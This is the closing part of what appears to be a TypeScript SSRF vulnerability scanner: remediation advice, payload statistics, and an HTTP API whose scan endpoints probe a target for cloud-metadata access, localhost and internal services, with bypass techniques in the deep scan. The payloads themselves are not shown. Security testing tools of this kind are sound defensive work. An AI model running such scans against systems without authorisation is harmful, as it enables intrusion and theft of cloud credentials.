      'file-protocol': 'Never pass user input to file reading functions. Validate and sanitize URLs strictly.',
      'redirect': 'Disable automatic redirect following for user-supplied URLs. Resolve and validate final destination before accessing.',
      'dns-rebinding': 'Implement DNS pinning (resolve once, use resolved IP). Use allowlists. Consider time-based DNS validation.',
      'header-based': 'Never use client-supplied headers (X-Forwarded-*, Host, etc.) for routing decisions. Strip untrusted headers.'
    };
    
    return remediations[category] || 'Implement comprehensive SSRF protection: validate URLs, use allowlists, block internal IPs/cloud metadata, disable redirects, use DNS pinning.';
  }

  /**
   * Get payload statistics
   */
  getPayloadStats(): { total: number; byCategory: Record<string, number>; bySeverity: Record<string, number> } {
    const byCategory: Record<string, number> = {};
    const bySeverity: Record<string, number> = {};
    
    for (const payload of SSRF_PAYLOADS) {
      byCategory[payload.category] = (byCategory[payload.category] || 0) + 1;
      bySeverity[payload.severity] = (bySeverity[payload.severity] || 0) + 1;
    }
    
    return { total: SSRF_PAYLOADS.length, byCategory, bySeverity };
  }

  /**
   * Get available scan types
   */
  getScanTypes(): string[] {
    return [...new Set(SSRF_PAYLOADS.map(p => p.category))];
  }
}

// ============================================================================
// HTTP API Server
// ============================================================================

const scanner = new SSRFScanner();

console.log('[SSRF Scanner] Starting server on port 3042...');
console.log(`[SSRF Scanner] Total payloads loaded: ${scanner.getPayloadStats().total}`);
console.log(`[SSRF Scanner] Categories: ${scanner.getScanTypes().join(', ')}`);

serve({
  port: 3042,
  fetch(req: Request): Response {
    const url = new URL(req.url);
    
    const corsHeaders = {
      'Access-Control-Allow-Origin': '*',
      'Access-Control-Allow-Methods': 'GET, POST, OPTIONS',
      'Access-Control-Allow-Headers': 'Content-Type, Authorization',
      'Content-Type': 'application/json'
    };

    if (req.method === 'OPTIONS') {
      return new Response(null, { status: 204, headers: corsHeaders });
    }

    // Health check endpoint
    if (url.pathname === '/health') {
      return Response.json({
        status: 'ok',
        service: 'ssrf-scanner',
        version: '2.0.0-production',
        mode: 'production',
        features: ['real-http-requests', 'timing-analysis', 'cloud-metadata-detection', 'service-fingerprinting'],
        payloadCount: scanner.getPayloadStats().total,
        timestamp: new Date().toISOString()
      }, { headers: corsHeaders });
    }

    // Payload statistics
    if (url.pathname === '/api/stats') {
      return Response.json({
        success: true,
        data: scanner.getPayloadStats()
      }, { headers: corsHeaders });
    }

    // Available scan types
    if (url.pathname === '/api/types') {
      return Response.json({
        success: true,
        data: scanner.getScanTypes()
      }, { headers: corsHeaders });
    }

    // Main scan endpoint
    if (url.pathname === '/api/scan' && req.method === 'POST') {
      return req.json().then(async (body: ScanRequest) => {
        if (!body.target) {
          return Response.json({
            success: false,
            error: 'Target URL is required'
          }, { status: 400, headers: corsHeaders });
        }

        console.log(`[SSRF Scanner] Starting production scan: ${body.target}`);
        
        const result = await scanner.scan(body);
        
        console.log(`[SSRF Scanner] Scan complete: ${result.vulnerabilities.length} vulnerabilities found`);
        
        return Response.json(result, { headers: corsHeaders });
      }).catch(() => {
        return Response.json({
          success: false,
          error: 'Invalid JSON body'
        }, { status: 400, headers: corsHeaders });
      });
    }

    // Quick scan - focus on highest impact targets
    if (url.pathname === '/api/quick-scan' && req.method === 'POST') {
      return req.json().then(async (body: ScanRequest) => {
        if (!body.target) {
          return Response.json({
            success: false,
            error: 'Target URL is required'
          }, { status: 400, headers: corsHeaders });
        }

        // Focus on most critical attack vectors
        body.scanTypes = ['cloud-metadata', 'localhost', 'internal-services'];
        
        const result = await scanner.scan(body);
        return Response.json(result, { headers: corsHeaders });
      }).catch(() => {
        return Response.json({
          success: false,
          error: 'Invalid JSON body'
        }, { status: 400, headers: corsHeaders });
      });
    }

    // Deep scan - comprehensive including bypass techniques
    if (url.pathname === '/api/deep-scan' && req.method === 'POST') {
      return req.json().then(async (body: ScanRequest) => {
        if (!body.target) {
          return Response.json({
            success: false,
            error: 'Target URL is required'
          }, { status: 400, headers: corsHeaders });
        }

        // Run all scan types
        delete body.scanTypes; // This will cause all types to be tested
        
        const result = await scanner.scan(body);
        return Response.json(result, { headers: corsHeaders });
      }).catch(() => {
        return Response.json({
          success: false,
          error: 'Invalid JSON body'
        }, { status: 400, headers: corsHeaders });
      });
    }

    return Response.json({
      success: false,
      error: 'Endpoint not found',
      availableEndpoints: ['/health', '/api/stats', '/api/types', '/api/scan', '/api/quick-scan', '/api/deep-scan']
    }, { status: 404, headers: corsHeaders });
  }
});

console.log('[SSRF Scanner] Server ready at http://localhost:3042');
console.log('[SSRF Scanner] Production mode enabled with real HTTP testing');
